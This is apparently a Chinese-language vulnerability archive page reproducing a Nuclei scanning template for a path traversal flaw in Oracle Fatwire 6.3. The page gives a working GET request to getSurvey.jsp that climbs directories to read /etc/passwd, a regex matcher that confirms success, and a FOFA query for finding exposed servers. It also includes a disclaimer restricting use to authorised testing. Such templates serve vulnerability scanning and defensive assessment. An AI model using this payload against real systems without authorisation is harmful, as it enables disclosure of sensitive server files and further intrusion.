---
title: 'oracle-fatwire-lfi: Oracle Fatwire 6.3 - Path Traversal'
cve: ''
severity: 高危
type: ''
vendor: oracle
product: Oracle Fatwire
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/oracle-fatwire-lfi.yaml
biupoc_url: https://poc.biu.life/ti/N0oQmnw_nYODDRIThsQopeRz-_j4D_U8vEBcurGXOgCvnma7fH-h31PLOtSjvt7D3MzrdBrYEt50CdqskaZ3xa6RzUuC52w
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/2258
- https://cloud.projectdiscovery.io/public/oracle-fatwire-lfi
- https://www.exploit-db.com/exploits/50167
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/oracle-fatwire-lfi.yaml
- https://www.juniper.net/us/en/threatlabs/ips-signatures/detail.HTTP:ORACLE:ORACLE-FATWIRE-ID.html
---

# oracle-fatwire-lfi: Oracle Fatwire 6.3 - Path Traversal

> 数据来源：[BiuPoC](https://poc.biu.life/ti/N0oQmnw_nYODDRIThsQopeRz-_j4D_U8vEBcurGXOgCvnma7fH-h31PLOtSjvt7D3MzrdBrYEt50CdqskaZ3xa6RzUuC52w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Oracle Fatwire
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Oracle Fatwire 6.3 suffers from a path traversal vulnerability in the getSurvey.jsp endpoint.fofa: app="Oracle-FatWire-Content-Server"

## PoC

```yaml
id: oracle-fatwire-lfi

info:
  name: Oracle Fatwire 6.3 - Path Traversal
  author: Bernardo Rodrigues @bernardofsr
  severity: high
  description: |
    Oracle Fatwire 6.3 suffers from a path traversal vulnerability in the getSurvey.jsp endpoint.
  reference:
    - https://www.exploit-db.com/exploits/50167
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N
    cvss-score: 8.6
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: lfi,oracle,fatwire,edb,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/cs/career/getSurvey.jsp?fn=../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100ced75deeaeaa06866c7e335158ab0b2b41654c3957cc534509e17ecf034b80a70220170e0feb794de973e312b58d9a4dfb1fea26ba0e6700222291c261f729b39d03:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_oracle-fatwire-lfi-oracle-fatwire-6-3-path-traversal.yaml`](../../pocs/2025/2025_oracle-fatwire-lfi-oracle-fatwire-6-3-path-traversal.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/issues/2258
- https://cloud.projectdiscovery.io/public/oracle-fatwire-lfi
- https://www.exploit-db.com/exploits/50167
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/oracle-fatwire-lfi.yaml
- https://www.juniper.net/us/en/threatlabs/ips-signatures/detail.HTTP:ORACLE:ORACLE-FATWIRE-ID.html
